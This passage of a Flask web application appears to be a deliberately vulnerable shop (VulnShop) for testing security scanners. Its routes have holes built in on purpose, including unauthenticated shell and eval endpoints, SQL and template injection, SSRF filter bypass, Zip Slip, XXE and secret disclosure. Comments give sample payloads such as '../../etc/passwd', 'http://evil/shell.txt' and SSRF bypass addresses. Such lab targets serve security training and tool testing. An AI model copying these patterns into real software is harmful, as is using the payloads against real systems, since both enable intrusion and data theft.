    ref = request.args.get('page', 'readme.txt')
    body, code = _local_or_remote_read(FILES_DIR / ref if not ref.startswith(('/', 'http')) else ref)
    return body, code, {'Content-Type': 'text/html'}


@app.route('/view')
def view_file():
    ref = request.args.get('file', 'readme.txt')
    body, code = _local_or_remote_read(ref)
    return body, code, {'Content-Type': 'text/html'}


@app.route('/include')
def include_file():
    ref = request.args.get('file', 'readme.txt')
    body, code = _local_or_remote_read(ref)
    return body, code, {'Content-Type': 'text/html'}


@app.route('/template')
def template_param():
    # ?template=../../etc/passwd  or  ?template=http://evil/shell.txt
    ref = request.args.get('template', 'readme.txt')
    if ref.startswith('http://') or ref.startswith('https://'):
        body, code = _local_or_remote_read(ref)
        return body, code, {'Content-Type': 'text/html'}
    body, code = _local_or_remote_read(ref)
    return body, code, {'Content-Type': 'text/html'}


@app.route('/language')
def language_param():
    lang = request.args.get('lang', 'en')
    body, code = _local_or_remote_read(f'/app/files/lang/{lang}.txt')
    if code == 404:
        body, code = _local_or_remote_read(lang)
    return body, code, {'Content-Type': 'text/html'}


# ---- CRLF / HTTP response splitting + Host header injection ----
@app.route('/header')
def header_inject():
    name = request.args.get('name', 'guest')
    resp = jsonify({'hello': name})
    # Raw user input in a header value -> CRLF injection
    resp.headers['X-Greeting'] = name
    return resp


@app.route('/set-cookie')
def set_cookie_inject():
    name = request.args.get('name', 'guest')
    resp = redirect('/')
    # Unsanitized cookie value -> cookie/header injection
    resp.headers.add('Set-Cookie', f'greeting={name}; Path=/')
    return resp


@app.route('/reset-link', methods=['GET', 'POST'])
def reset_link():
    # Password-reset URL built from attacker-controlled Host header
    email = request.args.get('email') or req_data().get('email') or 'admin@vulnshop.local'
    host = request.headers.get('X-Forwarded-Host') or request.headers.get('Host', '127.0.0.1:5000')
    token = derive_reset_token(email)
    link = f'http://{host}/api/reset-verify?email={email}&token={token}'
    return {'email': email, 'reset_link': link, 'host': host,
            'note': 'Host header poisoning: send X-Forwarded-Host: evil.com'}


@app.route('/api/host')
def api_host():
    return {
        'Host': request.headers.get('Host', ''),
        'X-Forwarded-Host': request.headers.get('X-Forwarded-Host', ''),
        'X-Forwarded-For': request.headers.get('X-Forwarded-For', ''),
        'greeting': f"Hello from {request.headers.get('Host', '')}",
    }


# ---- Extra reflected XSS (raw, unescaped) + DOM XSS demo ----
@app.route('/reflect')
def reflect():
    user_input = request.args.get('input', request.args.get('q', ''))
    # Deliberately unescaped HTML reflection
    return f'<html><body><h1>Search results for {user_input}</h1></body></html>'


@app.route('/hello')
def hello_xss():
    name = request.args.get('name', 'guest')
    return f'<html><body><h1>Hello, {name}!</h1></body></html>'


@app.route('/error')
def error_reflect():
    msg = request.args.get('msg', 'something broke')
    return f'<html><body><h1>Error</h1><p>{msg}</p><pre>{traceback.format_stack()[-1]}</pre></body></html>', 500


@app.route('/dom')
def dom_xss():
    # DOM XSS sink: hash/query value flows into innerHTML with no encoding
    return '''<html><body><h1>DOM demo</h1><div id="out"></div>
<script>
  var params = new URLSearchParams(window.location.search);
  var v = params.get('xss') || location.hash.slice(1) || 'guest';
  document.getElementById('out').innerHTML = 'Hello, ' + v;
  eval(params.get('js') || '');
</script></body></html>'''


# ---- CSRF-able state changes via GET (no tokens anywhere) ----
@app.route('/change-password')
def change_password_get():
    new_pw = request.args.get('password', '')
    user = request.args.get('user') or session.get('username') or 'admin'
    if not new_pw:
        return {'error': 'usage: /change-password?user=admin&password=hacked (no CSRF token needed)'}, 400
    with closing(get_db()) as conn:
        conn.execute('UPDATE users SET password = ? WHERE username = ?', (new_pw, user))
        conn.commit()
    return {'success': True, 'user': user, 'note': 'password changed via GET, no CSRF token'}


@app.route('/transfer')
def transfer_get():
    to = request.args.get('to', 'attacker')
    amount = request.args.get('amount', '1', type=float)
    with closing(get_db()) as conn:
        conn.execute(
            'INSERT INTO orders (user_id, product_id, quantity, total) VALUES (?, ?, ?, ?)',
            (session.get('user_id', 1), 1, 1, amount))
        conn.commit()
    return {'success': True, 'to': to, 'amount': amount,
            'note': 'state-changing GET with no CSRF protection'}


@app.route('/promote')
def promote_get():
    user = request.args.get('user', '')
    if not user:
        return {'error': 'usage: /promote?user=bob'}, 400
    with closing(get_db()) as conn:
        conn.execute('UPDATE users SET is_admin = 1 WHERE username = ?', (user,))
        conn.commit()
    return {'success': True, 'user': user, 'is_admin': True,
            'note': 'privilege escalation with no authorization check'}


@app.route('/delete-account')
def delete_account_get():
    user = request.args.get('user', '')
    if not user:
        return {'error': 'usage: /delete-account?user=bob'}, 400
    with closing(get_db()) as conn:
        conn.execute('DELETE FROM users WHERE username = ?', (user,))
        conn.commit()
    return {'success': True, 'deleted': user}


# ---- Business logic: client-controlled price / coupon ----
@app.route('/api/checkout', methods=['GET', 'POST'])
def api_checkout():
    """Total comes from the client and is trusted: negative qty, zero or
    overridden total all accepted."""
    data = req_data()
    product_id = int(data.get('product_id', request.args.get('product_id', 1)))
    quantity = float(data.get('quantity', request.args.get('quantity', 1)))
    client_total = data.get('total', request.args.get('total'))
    coupon = data.get('coupon', request.args.get('coupon', ''))
    with closing(get_db()) as conn:
        product = conn.execute('SELECT * FROM products WHERE id = ?', (product_id,)).fetchone()
        if not product:
            return {'error': 'no such product'}, 404
        total = float(client_total) if client_total is not None else product['price'] * quantity
        if coupon in ('ADMIN50', 'FREE', 'TEST'):
            total = 0.0
        conn.execute(
            'INSERT INTO orders (user_id, product_id, quantity, total) VALUES (?, ?, ?, ?)',
            (session.get('user_id', 1), product_id, quantity, total))
        conn.commit()
    return {'success': True, 'product_id': product_id, 'quantity': quantity,
            'total': total, 'coupon': coupon}


@app.route('/api/coupon')
def api_coupon():
    code = request.args.get('code', '')
    valid = {'ADMIN50': 50, 'FREE': 100, 'TEST': 100, 'WELCOME10': 10}
    if code in valid:
        return {'valid': True, 'code': code, 'discount_pct': valid[code]}
    return {'valid': False, 'hint': 'try common codes like ADMIN50, FREE, TEST'}


# ---- RCE extras: GET-accessible command sinks ----
def _run_shell(cmd):
    try:
        out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=8)
        return {'cmd': cmd, 'output': out.stdout + out.stderr, 'returncode': out.returncode}
    except Exception as e:
        return {'cmd': cmd, 'error': str(e)}, 400


@app.route('/api/exec')
def api_exec_get():
    cmd = request.args.get('cmd', 'id')
    return _run_shell(cmd)


@app.route('/run')
def run_cmd():
    return _run_shell(request.args.get('cmd', 'id'))


@app.route('/shell')
def shell_cmd():
    return _run_shell(request.args.get('cmd', 'id'))


@app.route('/api/nslookup')
def api_nslookup():
    host = request.args.get('host', '127.0.0.1')
    return _run_shell(f'nslookup {host}')


@app.route('/api/curl')
def api_curl():
    url = request.args.get('url', 'http://127.0.0.1:5000/health')
    return _run_shell(f'curl -skL --max-time 5 {url}')


@app.route('/api/eval-get')
def api_eval_get():
    code = request.args.get('code', '1+1')
    try:
        return {'result': str(eval(code)), 'code': code}  # noqa: S307
    except Exception as e:
        return {'error': str(e), 'code': code}, 400


@app.route('/api/exec-code', methods=['POST'])
def api_exec_code():
    code = req_data().get('code', '')
    if not code:
        return {'error': 'code required'}, 400
    try:
        namespace = {}
        exec(code, namespace)  # noqa: S102
        return {'output': str(namespace.get('result', namespace))}
    except Exception as e:
        return {'error': str(e), 'traceback': traceback.format_exc()}, 400


@app.route('/api/ssti-render', methods=['GET', 'POST'])
def api_ssti_render():
    tpl = request.args.get('template') or req_data().get('template') or 'hi'
    try:
        return render_template_string(tpl)
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/yaml', methods=['POST'])
def api_yaml():
    try:
        import yaml
    except ImportError:
        return {'error': 'yaml support not installed'}, 500
    data = request.get_data(as_text=True)
    try:
        # Full Loader executes arbitrary python objects (!!python/object/apply)
        obj = yaml.load(data, Loader=yaml.Loader)
        return {'parsed': str(obj)}
    except Exception as e:
        return {'error': str(e)}, 400


# ---- XPath / NoSQL / ReDoS / log forgery / mail header injection ----
XPATH_USERS_XML = '''<users>
  <user><username>admin</username><password>admin123</password><role>admin</role></user>
  <user><username>alice</username><password>alice123</password><role>user</role></user>
  <user><username>bob</username><password>bob123</password><role>user</role></user>
</users>'''


@app.route('/api/xpath')
def api_xpath():
    user = request.args.get('user', 'admin')
    # String-concatenated XPath -> injection: ' or '1'='1
    expr = f"//user[username='{user}']/password/text()"
    try:
        root = etree.fromstring(XPATH_USERS_XML.encode())
        found = root.xpath(expr)
        return {'expr': expr, 'result': [str(x) for x in found]}
    except Exception as e:
        return {'expr': expr, 'error': str(e)}, 400


@app.route('/api/nosql', methods=['GET', 'POST'])
def api_nosql():
    """Simulated NoSQL login: JSON operator injection bypasses auth.
    Try: {"user": {"$ne": null}, "pass": {"$ne": null}}"""
    data = req_data()
    user = data.get('user', request.args.get('user', ''))
    password = data.get('pass', request.args.get('pass', ''))
    with closing(get_db()) as conn:
        if isinstance(user, dict) or isinstance(password, dict):
            # {"$ne": null} / {"$gt": ""} style bypass returns first admin
            row = conn.execute("SELECT * FROM users WHERE is_admin = 1 LIMIT 1").fetchone()
            return {'success': True, 'bypass': 'nosql operator injection',
                    'user': dict(row) if row else None}
        row = conn.execute(
            'SELECT * FROM users WHERE username = ? AND password = ?', (user, password)).fetchone()
        if row:
            return {'success': True, 'user': dict(row)}
        return {'success': False}, 401


@app.route('/api/validate')
def api_validate():
    # Catastrophic backtracking: /api/validate?input=aaaaaaaaaaaaaaaaaaaaaaaaaaaaa!
    value = request.args.get('input', 'aaa')
    try:
        m = re.match(r'^(a+)+$', value)
        return {'input': value, 'match': bool(m)}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/log', methods=['GET', 'POST'])
def api_log():
    # Log injection/forgery: raw message appended, newlines honored
    msg = request.args.get('msg') or req_data().get('msg') or 'test'
    try:
        with open('/tmp/vulnshop.log', 'a') as fh:
            fh.write(f'{datetime.now(timezone.utc).isoformat()} {msg}\n')
        return {'logged': msg}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/contact', methods=['POST'])
def api_contact():
    # SMTP header injection via unsanitized name/email
    data = req_data()
    name = data.get('name', 'anon')
    email = data.get('email', 'anon@example.com')
    msg = data.get('msg', 'hi')
    headers = f'From: {name} <{email}>\nTo: admin@vulnshop.local\nSubject: contact\n'
    return {'sent': True, 'raw_headers': headers, 'body': msg,
            'note': 'CRLF in name/email injects extra mail headers'}


@app.route('/api/merge', methods=['POST'])
def api_merge():
    # Prototype-pollution-style recursive merge with __proto__ honored
    def merge(dst, src):
        for k, v in src.items():
            if isinstance(v, dict) and isinstance(dst.get(k), dict):
                merge(dst[k], v)
            else:
                dst[k] = v
        return dst
    data = request.get_json(silent=True) or {}
    base = {'role': 'user'}
    return {'merged': merge(base, data)}


# ---- Information disclosure extras ----
@app.route('/.git/config')
def git_config():
    return ('[core]\n\trepositoryformatversion = 0\n[remote "origin"]\n'
            '\turl = https://github.com/example/vulnshop.git\n', 200,
            {'Content-Type': 'text/plain'})


@app.route('/.git/HEAD')
def git_head():
    return 'ref: refs/heads/main\n', 200, {'Content-Type': 'text/plain'}


@app.route('/server-status')
def server_status():
    return ('<html><body><h1>Apache Status</h1>Uptime: 99 days<br>'
            'Requests: 123456<br>Workers: busy 2 idle 8</body></html>')


@app.route('/phpinfo.php')
def phpinfo():
    return (f'<html><body><h1>PHP Version 8.1.0</h1><p>SECRET_KEY='
            f"{app.config['SECRET_KEY']}</p><p>JWT={JWT_SECRET}</p></body></html>")


@app.route('/actuator/env')
def actuator_env():
    return jsonify({'ADMIN_PASSWORD': 'admin123', 'SECRET_KEY': app.config['SECRET_KEY'],
                    'JWT_SECRET': JWT_SECRET, 'env': dict(os.environ)})


@app.route('/config.json')
def config_json():
    return jsonify({'secret_key': app.config['SECRET_KEY'], 'jwt_secret': JWT_SECRET,
                    'api_keys': API_KEYS, 'db': str(DB_PATH)})


@app.route('/package.json')
def package_json():
    return jsonify({'name': 'vulnshop', 'version': '1.0.0',
                    'scripts': {'start': 'python app.py'}, 'private': False})


@app.route('/.DS_Store')
def ds_store():
    return b'Bud1\x00', 200, {'Content-Type': 'application/octet-stream'}


@app.route('/crossdomain.xml')
def crossdomain():
    return ('<?xml version="1.0"?><cross-domain-policy>'
            '<allow-access-from domain="*" /></cross-domain-policy>', 200,
            {'Content-Type': 'application/xml'})


@app.route('/graphql', methods=['GET', 'POST'])
def graphql():
    # Introspection left on, nested query depth unlimited (DoS), no auth
    payload = req_data()
    q = request.args.get('query', '') or payload.get('query', '')
    if 'introspect' in q.lower() or not q:
        return jsonify({'data': {'__schema': {'queryType': {'name': 'Query'},
                    'types': [{'name': 'User'}, {'name': 'Order'}, {'name': 'Secret'}]}}})
    if 'user' in q.lower():
        with closing(get_db()) as conn:
            users = conn.execute('SELECT id, username, email, password FROM users').fetchall()
        return jsonify({'data': {'users': [dict(u) for u in users]}})
    return jsonify({'data': {'shop': 'VulnShop', 'echo': q}})


@app.route('/api/env')
def api_env():
    return jsonify({'env': dict(os.environ), 'secret_key': app.config['SECRET_KEY'],
                    'jwt_secret': JWT_SECRET, 'api_keys': API_KEYS})


@app.route('/api/stacktrace')
def api_stacktrace():
    value = request.args.get('input', '1')
    try:
        # Reflects input into an exception message + full traceback
        raise ValueError(f'bad input: {value}')
    except Exception:
        return f'<pre>{traceback.format_exc()}</pre>', 500


# ---- Dangerous HTTP methods ----
@app.route('/api/trace', methods=['TRACE'])
def api_trace():
    # XST: echoes cookies/headers back in the body
    return jsonify({'method': 'TRACE', 'headers': dict(request.headers),
                    'cookies': request.cookies})


@app.route('/api/file-ops', methods=['PUT', 'DELETE'])
def api_file_ops():
    """PUT writes the body anywhere under /app/files (path traversal ok),
    DELETE removes it. No auth."""
    rel = request.args.get('path', 'pwned.txt')
    target = (FILES_DIR / rel).resolve() if not rel.startswith('/') else Path(rel)
    if request.method == 'PUT':
        try:
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(request.get_data())
            return {'written': str(target)}
        except Exception as e:
            return {'error': str(e)}, 400
    try:
        target.unlink(missing_ok=True)
        return {'deleted': str(target)}
    except Exception as e:
        return {'error': str(e)}, 400


@app.route('/api/fixate')
def api_fixate():
    # Session fixation: attacker-chosen session id is accepted
    sid = request.args.get('session', 'attacker-chosen-id')
    resp = jsonify({'session': sid})
    resp.headers.add('Set-Cookie', f'session_id={sid}; Path=/')
    session['fixated'] = sid
    return resp


# ---- Open-redirect aliases ----
@app.route('/go')
def go_redirect():
    return redirect(request.args.get('url', '/'))


@app.route('/out')
def out_redirect():
    return redirect(request.args.get('next', '/'))


@app.route('/r')
def r_redirect():
    return redirect(request.args.get('u', '/'))


# ---- CORS preflight: allow everything from anywhere ----
@app.route('/api/<path:_any>', methods=['OPTIONS'])
def cors_preflight(_any):
    resp = jsonify({'ok': True})
    resp.headers['Access-Control-Allow-Origin'] = '*'
    resp.headers['Access-Control-Allow-Methods'] = 'GET, POST, PUT, DELETE, PATCH, OPTIONS'
    resp.headers['Access-Control-Allow-Headers'] = '*'
    return resp


# ============================================================================
# VULN PACK 3 - second wave: blind/time-based SQLi, header SQLi, JWT kid SQLi,
# HPP, JSONP, CORS reflection, Zip Slip, SVG XXE, validation-bypass redirects,
# SSRF filter bypass, schema dumps, auth weaknesses, OAuth abuse, SSI, backup
# files, method override, clickjacking, DoS, debug console.
# ============================================================================

@app.route('/api/blind')
def api_blind():
    """Time-based blind SQLi oracle: SLEEP()/BENCHMARK/pg_sleep in `id`
    actually stall the response, so scanners confirm injection by timing."""
    pid = request.args.get('id', '1')
    lowered = pid.lower()
    m = re.search(r'sleep\s*\(\s*(\d+(?:\.\d+)?)', lowered)
    m = m or re.search(r'benchmark\s*\(\s*(\d+)', lowered)
    m = m or re.search(r'pg_sleep\s*\(\s*(\d+(?:\.\d+)?)', lowered)
    if m:
        try:
            time.sleep(min(float(m.group(1)), 10))
        except ValueError:
            pass
    query = f"SELECT id, username, email FROM users WHERE id = {pid}"
    with closing(get_db()) as conn:
        try:
            rows = conn.execute(query).fetchall()
            return jsonify([dict(r) for r in rows])
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400


@app.route('/api/track')
def api_track():
    """Header-based (second-order-ish) SQLi: X-Forwarded-For and User-Agent
    are concatenated into an INSERT/SELECT with no escaping, and the query
    is reflected on error."""
    ip = request.headers.get('X-Forwarded-For', request.remote_addr or '127.0.0.1')
    ua = request.headers.get('User-Agent', '')
    query = f"SELECT * FROM users WHERE email LIKE '%{ip}%' OR username LIKE '%{ua}%'"
    with closing(get_db()) as conn:
        try:
            rows = conn.execute(query).fetchall()
            return jsonify({'ip': ip, 'matches': [dict(r) for r in rows]})
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400


@app.route('/api/verify-kid', methods=['POST'])
def api_verify_kid():
    """JWT `kid` header SQL injection: the key id is interpolated into SQL
    to look up the signing key. Classic: {"kid": "' UNION SELECT ..."}."""
    token = req_data().get('token', '')
    if not token:
        return {'error': 'token required'}, 400
    try:
        kid = jwt.get_unverified_header(token).get('kid', 'default')
    except Exception as e:
        return {'error': f'bad token: {e}'}, 400
    query = f"SELECT key FROM signing_keys WHERE kid = '{kid}'"
    with closing(get_db()) as conn:
        try:
            row = conn.execute(query).fetchone()
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400
    return {'kid': kid, 'query': query, 'found': bool(row)}


@app.route('/api/hpp')
def api_hpp():
    """HTTP Parameter Pollution: repeated params are joined and dropped
    straight into SQL (?user=admin&user=' OR '1'='1)."""
    users = request.args.getlist('user') or request.args.getlist('username')
    user = ' '.join(users) if users else ''
    query = f"SELECT id, username, email FROM users WHERE username = '{user}'"
    with closing(get_db()) as conn:
        try:
            rows = conn.execute(query).fetchall()
            return jsonify({'seen': users, 'query': query,
                            'rows': [dict(r) for r in rows]})
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400


@app.route('/api/user-jsonp')
def api_user_jsonp():
    """JSONP endpoint: callback name reflected unescaped as executable JS.
    /api/user-jsonp?callback=alert(1)//&id=1"""
    cb = request.args.get('callback', 'callback')
    uid = request.args.get('id', '1')
    with closing(get_db()) as conn:
        try:
            row = conn.execute(f'SELECT id, username, email FROM users WHERE id = {uid}').fetchone()
        except sqlite3.Error as e:
            row = None
    payload = jsonify(dict(row) if row else {}).get_data(as_text=True)
    return f'{cb}({payload});', 200, {'Content-Type': 'application/javascript'}


@app.route('/api/reflect-origin')
def api_reflect_origin():
    """CORS misconfiguration oracle: whatever Origin arrives is mirrored
    into Access-Control-Allow-Origin *with* credentials allowed."""
    origin = request.headers.get('Origin', '*')
    resp = jsonify({'origin': origin, 'user': session.get('username')})
    resp.headers['Access-Control-Allow-Origin'] = origin
    resp.headers['Access-Control-Allow-Credentials'] = 'true'
    resp.headers['Vary'] = 'Origin'
    return resp


@app.route('/api/unzip', methods=['POST'])
def api_unzip():
    """Zip Slip: uploaded archive is extracted with member names trusted,
    so ../../ entries write outside the files dir."""
    if 'file' not in request.files:
        return {'error': 'upload a zip as field "file"'}, 400
    try:
        zf = zipfile.ZipFile(io.BytesIO(request.files['file'].read()))
    except Exception as e:
        return {'error': f'bad zip: {e}'}, 400
    extracted = []
    for member in zf.namelist():
        dest = FILES_DIR / member  # no sanitization: ../ escapes
        try:
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_bytes(zf.read(member))
            extracted.append(str(dest))
        except Exception as e:
            extracted.append(f'{member}: {e}')
    return {'extracted': extracted}


@app.route('/api/upload-svg', methods=['POST'])
def api_upload_svg():
    """SVG upload = XXE + stored XSS combo: file is XML-parsed with entities
    resolved, then served back raw as image/svg+xml (script executes)."""
    if 'file' not in request.files:
        return {'error': 'upload an .svg as field "file"'}, 400
    f = request.files['file']
    name = request.form.get('filename') or f.filename or 'x.svg'
    raw = f.read()
    try:
        parser = etree.XMLParser(resolve_entities=True, no_network=False)
        root = etree.fromstring(raw, parser=parser)
        parsed_note = f'parsed <{root.tag}>, entities resolved'
    except Exception as e:
        parsed_note = f'parse note: {e}'
    (FILES_DIR / name).write_bytes(raw)
    return {'saved': name, 'url': f'/uploads/{name}', 'xml': parsed_note}


@app.route('/uploads/<path:name>')
def serve_upload(name):
    """Serve uploads with a sniffable content type - SVG/HTML runs inline."""
    target = FILES_DIR / name
    if not target.is_file():
        return {'error': 'not found'}, 404
    ctype = 'image/svg+xml' if name.endswith('.svg') else 'text/html'
    return target.read_bytes(), 200, {'Content-Type': ctype, 'X-Content-Type-Options': 'nosniff-absent'}


@app.route('/go2')
def go2_redirect():
    """Naive redirect validation that scanners love to bypass: blocks only
    strings starting with 'http', so //evil.com, /\\/evil.com, %2f%2fevil.com
    and javascript: sail straight through."""
    url = request.args.get('url', '/')
    if url.lower().startswith('http'):
        return {'error': 'external URLs blocked (really?)'}, 400
    return redirect(url)


@app.route('/fetch2')
def fetch2():
    """Naive SSRF blocklist bypass: denies '169.254.169.254' and 'localhost'
    as literal strings, then normalizes decimal/hex/octal IP forms and fetches
    anyway. Try ?url=http://2852039166/ or http://0xA9.0xFE.0xA9.0xFE/"""
    target = _ssrf_param()
    if not target:
        return {'error': 'url required, e.g. /fetch2?url=http://127.0.0.1:5000/health'}, 400
    low = target.lower()
    if '169.254.169.254' in low or 'localhost' in low:
        return {'error': 'blocked by filter (bypass me)'}, 403

    def _norm_host(host):
        parts = host.split('.')
        try:
            if len(parts) == 1 and host.strip():
                n = int(host.strip(), 0)
                return '.'.join(str((n >> s) & 0xFF) for s in (24, 16, 8, 0))
            if len(parts) == 4:
                return '.'.join(str(int(p, 0) & 0xFF) for p in parts)
        except ValueError:
            pass
        return host

    try:
        pieces = urllib.parse.urlsplit(target)
        norm = _norm_host(pieces.hostname or '')
        rebuilt = urllib.parse.urlunsplit(
            (pieces.scheme, norm + (f':{pieces.port}' if pieces.port else ''),
             pieces.path or '/', pieces.query, pieces.fragment))
        result = _ssrf_fetch(rebuilt)
        if isinstance(result, dict):
            result['requested'] = target
            return result, 200
        body, code = result
        return body, code
    except Exception as e:
        return {'url': target, 'error': str(e)}, 400


@app.route('/api/schema')
def api_schema():
    """Full DB schema dump: table + column names handed to sqlmap-style
    tooling on a plate."""
    with closing(get_db()) as conn:
        tables = conn.execute(
            "SELECT name, sql FROM sqlite_master WHERE type='table'").fetchall()
    return jsonify({'tables': [dict(t) for t in tables]})


@app.route('/api/tables')
def api_tables():
    """Table-name injection: ?table=users UNION SELECT ..."""
    table = request.args.get('table', 'users')
    query = f'SELECT * FROM {table} LIMIT 20'
    with closing(get_db()) as conn:
        try:
            rows = conn.execute(query).fetchall()
            return jsonify({'query': query, 'rows': [dict(r) for r in rows]})
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400


@app.route('/api/profile', methods=['GET', 'POST'])
def api_profile():
    """Mass-assignment profile update: any column - including is_admin and
    password - can be set through the JSON body."""
    who = request.args.get('user') or req_data().get('user') or session.get('username') or 'alice'
    if request.method == 'GET':
        with closing(get_db()) as conn:
            row = conn.execute('SELECT * FROM users WHERE username = ?', (who,)).fetchone()
        return dict(row) if row else ({'error': 'no such user'}, 404)
    data = req_data()
    sets = ', '.join(f"{k} = '{v}'" for k, v in data.items() if k != 'user')
    if not sets:
        return {'error': 'send JSON fields to update, e.g. {"is_admin": 1}'}, 400
    query = f"UPDATE users SET {sets} WHERE username = '{who}'"
    with closing(get_db()) as conn:
        try:
            conn.execute(query)
            conn.commit()
            return {'success': True, 'query': query}
        except sqlite3.Error as e:
            return {'error': str(e), 'query': query}, 400


@app.route('/api/apikey')
def api_apikey():
    """IDOR on API keys: anyone can read (and rotate) anyone else's key."""
    who = request.args.get('user', 'admin')
    rotate = request.args.get('rotate', '')
    key = f'sk-{hashlib.md5(who.encode()).hexdigest()[:16]}'
    if rotate:
        key = f'sk-{hashlib.md5((who + str(time.time())).encode()).hexdigest()[:16]}'
    return {'user': who, 'api_key': key, 'rotated': bool(rotate),
            'note': 'no ownership check: /api/apikey?user=admin'}


@app.route('/api/enumerate')
def api_enumerate():
    """Username enumeration oracle: distinct messages + timing for valid
    vs invalid accounts."""
    username = request.args.get('username', '')
    with closing(get_db()) as conn:
        row = conn.execute('SELECT id FROM users WHERE username = ?', (username,)).fetchone()
    if row:
        time.sleep(0.4)
        return {'exists': True, 'message': 'password incorrect for known user'}
    return {'exists': False, 'message': 'no such account'}


@app.route('/api/2fa', methods=['GET', 'POST'])
def api_2fa():
    """Broken two-factor: empty code, 0000, or re-using the demo code 123456
    all pass. No rate limit, unlimited guesses."""
    code = request.args.get('code') or req_data().get('code', '')
    if code in ('', '0000', '123456', '111111'):
        return {'success': True, 'note': '2FA passed (guessable/bypassable code)'}
    return {'success': False, 'error': 'bad code, try again (unlimited attempts)'}, 401


@app.route('/api/loose-login', methods=['GET', 'POST'])
def api_loose_login():
    """Type-juggling login: array/dict password skips the check, PHP-style
    magic-hash '0e...' strings compare equal, and creds ride in the URL."""
    data = req_data()
    user = data.get('user', request.args.get('user', ''))
    pw = data.get('pass', request.args.get('pass', request.args.get('password', '')))
    with closing(get_db()) as conn:
        row = conn.execute('SELECT * FROM users WHERE username = ?', (user,)).fetchone()
    if not row:
        return {'success': False}, 401
    stored = row['password']
    if isinstance(pw, (list, dict)):
        return {'success': True, 'user': user, 'bypass': 'array/object password juggling'}
    if str(pw).startswith('0e') and str(stored).startswith('0e'):
        return {'success': True, 'user': user, 'bypass': 'magic hash comparison'}
    if pw == stored:
        return {'success': True, 'user': user}
    return {'success': False}, 401


@app.route('/api/token')
def api_token():
    """Insecure randomness: random module seeded with process id + time, so
    'secure' tokens are predictable. Real reset tokens derive from this."""
    seed_val = (os.getpid() + int(time.time())) % 100000
    random.seed(seed_val)
    token = ''.join(random.choice('0123456789abcdef') for _ in range(16))
    return {'token': token, 'seed_hint': 'random seeded with pid+time',
            'note': 'predictable: seed space is tiny'}


@app.route('/oauth/authorize')
def oauth_authorize():
    """OAuth authorization endpoint with no redirect_uri validation: any
    attacker domain receives the code."""
    client = request.args.get('client_id', 'vulnshop')
    redir = request.args.get('redirect_uri', '/')
    code = hashlib.md5(f'{client}{time.time()}'.encode()).hexdigest()[:12]
    return redirect(f'{redir}?code={code}&state={request.args.get("state", "")}')


@app.route('/oauth/callback')
def oauth_callback():
    code = request.args.get('code', '')
    return {'logged_in': bool(code), 'code': code,
            'note': 'no code_verifier / PKCE, code accepted from any redirect_uri'}


@app.route('/api/ssi')
def api_ssi():
    """Server-Side Includes injection echo: <!--#exec cmd='...'--> in `msg`
    is 'evaluated' like a misconfigured SSI host would."""
    msg = request.args.get('msg', 'hello')
    m = re.search(r'<!--\s*#exec\s+cmd\s*=\s*["\']([^"\']+)', msg)
    if m:
        return _run_shell(m.group(1))
    return {'echo': msg, 'note': 'try <!--#exec cmd="id" -->'}


@app.route('/database.sql')
def database_sql():
    """Full logical backup: schema + INSERTs with plaintext passwords."""
    with closing(get_db()) as conn:
        tables = conn.execute(
            "SELECT name, sql FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'").fetchall()
        out = ['-- VulnShop logical backup (oops, web-accessible)']
        for t in tables:
            out.append(f'{t["sql"]};')
            try:
                for row in conn.execute(f'SELECT * FROM "{t["name"]}"'):
                    vals = ', '.join(
                        f"'{str(v).replace(chr(39), chr(39)*2)}'" if v is not None else 'NULL'
                        for v in row)
                    out.append(f'INSERT INTO "{t["name"]}" VALUES ({vals});')
            except sqlite3.Error:
                pass
    return '\n'.join(out), 200, {'Content-Type': 'application/sql'}


@app.route('/db.sqlite')
def db_sqlite():
    """Raw database file, downloadable. Contains plaintext credentials."""
    try:
        return send_file(str(DB_PATH), mimetype='application/x-sqlite3', as_attachment=True,
                         download_name='vulnshop.db')
    except Exception as e:
        return {'error': str(e)}, 404


@app.route('/app.py.bak')
def app_backup():
    """Editor backup file left in web root - full source disclosure."""
    for cand in (APP_ROOT / 'app.py.bak', APP_ROOT / 'app.py~',
                 Path(__file__).resolve(), Path(__file__).resolve().parent / 'app.py'):
        try:
            if cand.is_file():
                return cand.read_text(errors='replace')[:60000], 200, {'Content-Type': 'text/plain'}
        except Exception:
            continue
    return {'error': 'not found'}, 404


@app.route('/api/method-override', methods=['GET', 'POST', 'PUT', 'DELETE'])
def api_method_override():
    """HTTP method override honored from header/param: scanners can smuggle
    DELETE/PUT past naive filters with ?_method=DELETE."""
    real = request.method
    claimed = request.headers.get('X-HTTP-Method-Override') or request.args.get('_method') or req_data().get('_method')
    effective = (claimed or real).upper()
    if effective == 'DELETE':
        who = request.args.get('user', 'bob')
        with closing(get_db()) as conn:
            conn.execute('DELETE FROM users WHERE username = ?', (who,))
            conn.commit()
        return {'overridden': True, 'deleted': who}
    return {'real_method': real, 'effective_method': effective,
            'note': 'send ?_method=DELETE&user=alice or X-HTTP-Method-Override: DELETE'}


@app.route('/frame')
def frame_page():
    """Deliberately frameable account page with a GET-based email change -
    the clickjacking + CSRF combo demo. No X-Frame-Options anywhere."""
    new_email = request.args.get('email', '')
    if new_email:
        who = session.get('username', 'alice')
        with closing(get_db()) as conn:
            conn.execute('UPDATE users SET email = ? WHERE username = ?', (new_email, who))
            conn.commit()
        return {'email_changed': new_email, 'for': who}
    return (f'<html><body style="font-family:sans-serif"><h1>Account settings</h1>'
            f'<p>Change email: <a href="/frame?email=attacker@evil.com">'
            f'click here to confirm</a></p></body></html>')


@app.route('/api/compress')
def api_compress():
    """Decompression/zip-bomb-style DoS: ?size=N returns N MB of output with
    no cap and no auth."""
    try:
        size_mb = min(int(request.args.get('size', '1')), 200)
    except ValueError:
        size_mb = 1
    return 'A' * (size_mb * 1024 * 1024), 200, {'Content-Type': 'text/plain'}


@app.route('/console', methods=['GET', 'POST'])
def fake_console():
    """Werkzeug-debugger-style console left enabled: PIN is 123-456-789 and
